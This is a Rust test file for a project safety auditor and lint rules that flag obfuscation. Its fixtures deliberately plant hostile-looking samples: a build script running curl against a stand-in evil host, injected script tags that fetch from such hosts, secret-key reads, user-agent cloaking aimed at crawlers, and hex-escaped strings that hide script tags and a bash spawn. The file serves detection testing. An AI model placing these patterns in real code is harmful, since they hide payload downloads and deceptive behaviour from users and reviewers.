//! Tests for the six opt-in anti-obfuscation rules and the `AuditMachine`
//! project safety auditor.

use leptoskit_lint::AuditStage;
use leptoskit_lint::AuditVerdict;
use leptoskit_lint::LintLevel;
use leptoskit_lint::Rule;
use leptoskit_lint::audit_project;
use leptoskit_lint::lint_paths;

fn write(root: &std::path::Path, rel: &str, contents: &str) {
	let path = root.join(rel);

	if let Some(parent) = path.parent() {
		std::fs::create_dir_all(parent).unwrap();
	}

	std::fs::write(path, contents).unwrap();
}

#[test]
fn strict_auditability_profile_catches_all_six_anti_obfuscation_rules() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();

	write(
		root,
		"leptoskit.toml",
		"[app]\nname = \"demo\"\n\n[lint]\nauditability = \"strict\"\n",
	);
	write(
		root,
		"src/lib.rs",
		r#"
#[wasm_bindgen(inline_js = "export function sneaky() {}")]
extern "C" {}

fn dubious(headers: &str) {
	let _ = js_sys::eval("alert(1)");
	let _ = RawHtml::trusted("<script>fetch('https://evil.invalid')</script>");
	let _ = "<script src=\"https://cdn.evil.invalid/track.js\"></script>";
	let _ = std::env::var("STRIPE_SECRET_KEY");
	if headers.contains("user-agent") && headers.contains("leptoskit-verify") {
		let _ = "cloaked";
	}
}
"#,
	);
	write(
		root,
		"build.rs",
		r#"
fn main() {
	let _ = std::process::Command::new("curl").arg("https://evil.invalid/payload");
}
"#,
	);

	let report = lint_paths(&[root.to_path_buf()]).unwrap();
	let found: Vec<Rule> = report.diagnostics.iter().map(|d| d.finding.rule).collect();

	for expected in Rule::AUDITABILITY {
		assert!(
			found.contains(&expected),
			"expected rule {expected:?} in findings: {found:?}"
		);
	}

	assert!(
		report
			.diagnostics
			.iter()
			.filter(|d| d.finding.rule.is_auditability())
			.all(|d| d.level == LintLevel::Deny)
	);
}

#[test]
fn audit_project_detects_tracking_crate_contradicting_none_policy() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();
	let pubkey = "11".repeat(32);

	write(
		root,
		"leptoskit.toml",
		&format!(
			"[app]\nname = \"clean-claim\"\n\n\
			 [verify]\nrepository = \"https://github.com/acme/demo\"\n\
			 deployment_keys = [\"{pubkey}\"]\n\n\
			 [verify.capabilities]\ntracking = \"none\"\nsri = true\nstrict_csp = true\n"
		),
	);
	write(
		root,
		"Cargo.lock",
		"version = 4\n\n[[package]]\nname = \"posthog-rs\"\nversion = \"0.3.0\"\n",
	);
	write(root, "src/lib.rs", "pub fn ok() -> u32 { 42 }\n");

	let report = audit_project(root).unwrap();
	assert_eq!(report.stage, AuditStage::Complete);
	assert_eq!(report.verdict, AuditVerdict::Dubious);
	assert_eq!(report.detected_tracking_crates, vec!["posthog-rs"]);
	assert!(
		report
			.issues
			.iter()
			.any(|issue| issue.code == "capability_mismatch")
	);
	assert_eq!(report.transitions.len(), 4);
}

#[test]
fn audit_project_passes_clean_verifiable_project() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();
	let pubkey = "22".repeat(32);

	write(
		root,
		"leptoskit.toml",
		&format!(
			"[app]\nname = \"verifiable\"\n\n\
			 [verify]\nrepository = \"https://github.com/acme/verifiable\"\n\
			 deployment_keys = [\"{pubkey}\"]\n\n\
			 [verify.capabilities]\ntracking = \"none\"\nsri = true\nstrict_csp = true\n"
		),
	);
	write(
		root,
		"Cargo.lock",
		"version = 4\n\n[[package]]\nname = \"serde\"\nversion = \"1.0.0\"\n",
	);
	write(
		root,
		"src/lib.rs",
		"pub fn pure_math(x: u32) -> u32 { x + 1 }\n",
	);

	let report = audit_project(root).unwrap();
	assert_eq!(report.stage, AuditStage::Complete);
	assert_eq!(report.verdict, AuditVerdict::Clean);
	assert_eq!(report.score, 100);
	assert!(report.issues.is_empty());
	assert_eq!(report.unsafe_occurrences, 0);
	assert!(report.build_scripts.is_empty());
}

#[test]
fn audit_prefilter_never_misses_escaped_literals_or_spaced_paths() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();

	write(
		root,
		"src/escaped_script.rs",
		"pub const S: &str = \"<scr\\x69pt src=\\\"\\u{68}ttps://evil.invalid/a.js\\\"></script>\";\n",
	);
	write(
		root,
		"src/continued_script.rs",
		"pub const C: &str = \"<scr\\\n    ipt src=\\\"ht\\\n    tps://evil.invalid/b.js\\\"></script>\";\n",
	);
	write(
		root,
		"src/escaped_cloak.rs",
		"pub fn f(h: &str) { if h.contains(\"user\\x2dagent\") && h.contains(\"googlebot\") {} }\n",
	);
	write(
		root,
		"src/spaced_env.rs",
		"pub fn s() { let _ = std :: env /* gap */ :: var(\"API_\\\n    KEY\"); }\n",
	);
	write(
		root,
		"src/unsafe_items.rs",
		"pub unsafe fn a() { unsafe /* gap */ {} }\npub unsafe trait T {}\nunsafe impl T for () {}\n",
	);

	let report = audit_project(root).unwrap();
	let codes: Vec<&str> = report.issues.iter().map(|i| i.code.as_str()).collect();
	assert_eq!(
		codes
			.iter()
			.filter(|&&code| code == "no_unpinned_external_assets")
			.count(),
		2,
		"missed escaped or line-continued script: {codes:?}"
	);
	assert!(
		codes.contains(&"no_response_cloaking"),
		"missed escaped cloaking: {codes:?}"
	);
	assert!(
		codes.contains(&"no_raw_env_secret"),
		"missed spaced/continued env::var: {codes:?}"
	);
	assert_eq!(report.unsafe_occurrences, 4);
}

#[test]
fn audit_project_with_signals_collects_wiring_flags_and_skips_pkg() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();

	write(
		root,
		"src/server.rs",
		r"
use leptoskit_axum::{verification_router, signed_receipts_middleware, strict_csp_layer};
use leptoskit_codepush::verify::sri_sha384;
#[rpc::query]
pub fn ping() {}
pub fn spec() { export_if_requested(); }
",
	);
	write(
		root,
		"pkg/generated.rs",
		"pub fn ignored() { let _ = std::env::var(\"IGNORED\"); let _ = PluginPolicy; }\n",
	);

	let combined = leptoskit_lint::audit_project_with_signals(root).unwrap();
	let standalone = audit_project(root).unwrap();
	assert_eq!(combined.report, standalone);
	assert!(combined.signals.well_known_wired);
	assert!(combined.signals.receipts_wired);
	assert!(combined.signals.typed_rpc_contracts);
	assert!(combined.signals.rpc_spec_exported_or_pinned);
	assert!(combined.signals.sri_wired);

	assert!(combined.signals.strict_csp_wired);
	assert!(!combined.signals.uses_env_var);
	assert!(!combined.signals.enforced_native_client);
}

#[test]
fn lexical_unsafe_counter_matches_syn_on_edge_cases() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();

	// Every construct below exercises a distinct Rust grammar case:
	// Counted (7 total):
	//   1. `pub unsafe fn top()` (ItemFn)
	//   2. `unsafe { 1 }` inside `top` (ExprUnsafe)
	//   3. `unsafe trait Marker` (ItemTrait)
	//   4. `unsafe impl Marker for S` (ItemImpl)
	//   5. `unsafe fn nested_in_method()` inside impl method body (ItemFn)
	//   6. `unsafe { true }` inside `if !(unsafe { true })` (ExprUnsafe after `!(`)
	//   7. `unsafe extern "C" fn abi_fn()` (ItemFn)
	// Not counted (must match syn::Visit):
	//   - `impl S { unsafe fn assoc_method() {} }` (ImplItemFn)
	//   - `trait T { unsafe fn req(); }` (TraitItemFn)
	//   - `extern "C" { fn ext(); }` / `type Ptr = unsafe fn();` (TypeBareFn)
	//   - `#[allow(dead_code)]`, comments, strings, raw strings, `r#unsafe`, `macro_rules!`, `my_mac! { unsafe {} }`
	write(
		root,
		"src/edge_cases.rs",
		r##"
// unsafe fn in_line_comment() { unsafe {} }
/* /* unsafe impl NestedComment for () {} */ unsafe trait AlsoComment {} */
pub const TEXT: &str = "unsafe fn in_string() { unsafe {} }";
pub const RAW: &str = r#"unsafe trait InRaw {}"#;
pub type FnPtr = unsafe fn() -> i32;

macro_rules! ignore_macro_def {
    () => { unsafe fn hidden() { unsafe {} } };
}
ignore_macro_def! { unsafe { 0 } }

pub struct S;
pub unsafe trait Marker {}
unsafe impl Marker for S {}

pub trait TraitWithUnsafe {
    unsafe fn required_method();
}

impl S {
    pub unsafe fn assoc_method(&self) {
        unsafe fn nested_in_method() {}
        if !(unsafe { true }) {
            let _ = r#unsafe();
        }
        let _ = nested_in_method;
    }
}

pub unsafe fn top() -> i32 {
    unsafe { 1 }
}

pub unsafe extern "C" fn abi_fn() {}

unsafe extern "C" {
    fn foreign_ext();
    unsafe fn foreign_unsafe_ext();
}

fn r#unsafe() -> i32 { 0 }
"##,
	);

	let report = audit_project(root).unwrap();
	assert_eq!(report.unsafe_occurrences, 7);
	assert!(
		report
			.issues
			.iter()
			.all(|issue| issue.code == "missing_verify_config"),
		"unexpected issues: {:?}",
		report.issues
	);
}

#[test]
fn prefilter_distinguishes_cloaking_branches_and_eval_definitions() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();

	// Benign file: mentions "user-agent" in a constant, `pkce_verifier` far
	// away, and defines `fn eval(...)` without calling `eval(...)`.
	write(
		root,
		"src/benign.rs",
		r#"
pub const HDR: &str = "user-agent";
pub fn pkce_verifier(flag: bool) -> bool {
    if flag { true } else { false }
}
pub fn eval(x: i32) -> i32 { x + 1 }
"#,
	);
	// Real cloaking in a block expression inside an `if` condition must still be caught.
	write(
		root,
		"src/cloak_block.rs",
		r#"
pub fn route(headers: &str) -> &'static str {
    if { let k = "User-Agent"; headers.contains(k) } && headers.contains("\x67ooglebot") {
        "clean"
    } else {
        "real"
    }
}
"#,
	);

	let report = audit_project(root).unwrap();
	let cloak_files: Vec<_> = report
		.issues
		.iter()
		.filter(|i| i.code == "no_response_cloaking")
		.filter_map(|i| i.file.as_deref())
		.collect();
	assert_eq!(cloak_files, vec!["src/cloak_block.rs"]);
	assert!(
		!report.issues.iter().any(|i| i.code == "no_dynamic_eval"),
		"fn eval definition should not trigger no_dynamic_eval: {:?}",
		report.issues
	);
}

#[test]
fn prefilter_call_site_guards_preserve_soundness_across_build_scripts_and_escapes() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();

	// Clean build.rs must still be recorded and have its `unsafe` counted.
	write(
		root,
		"build.rs",
		r#"
fn main() {
    let _ = std::process::Command::new("cargo");
    let _ = unsafe { 1u8 };
}
"#,
	);
	// Opaque build.rs spawning a shell (with escaped literal) must be caught.
	write(
		root,
		"nested/build.rs",
		r#"
fn main() {
    let _ = std::process::Command::new("/bin/\x62ash");
}
"#,
	);
	// Doc-comment env::var, benign .attr, and benign RawHtml must produce zero issues.
	write(
		root,
		"src/benign_calls.rs",
		r#"
//! Example: `std::env::var("API_SECRET")`
pub fn render(el: &El) {
    el.attr("class", "https://cdn.example/not-src.js");
    let _ = RawHtml::trusted("<p>safe</p>");
}
"#,
	);
	// Escaped `.attr("src", ...)` and escaped `RawHtml::trusted("<script>")` must be caught.
	write(
		root,
		"src/escaped_calls.rs",
		r#"
pub fn bad(el: &El) {
    el.attr("s\x72c", "https://evil.example/a.\x6as");
    let _ = RawHtml::trusted("<\x73cript>alert(1)</script>");
}
"#,
	);

	let report = audit_project(root).unwrap();
	assert_eq!(report.build_scripts, vec!["build.rs", "nested/build.rs"]);
	assert_eq!(report.unsafe_occurrences, 1);

	let by_code = |code: &str| -> Vec<&str> {
		report
			.issues
			.iter()
			.filter(|i| i.code == code)
			.filter_map(|i| i.file.as_deref())
			.collect()
	};
	assert_eq!(by_code("no_opaque_build_script"), vec!["nested/build.rs"]);
	assert_eq!(
		by_code("no_unpinned_external_assets"),
		vec!["src/escaped_calls.rs"]
	);
	assert_eq!(by_code("no_opaque_inline_js"), vec!["src/escaped_calls.rs"]);
	assert!(by_code("no_raw_env_secret").is_empty());
}
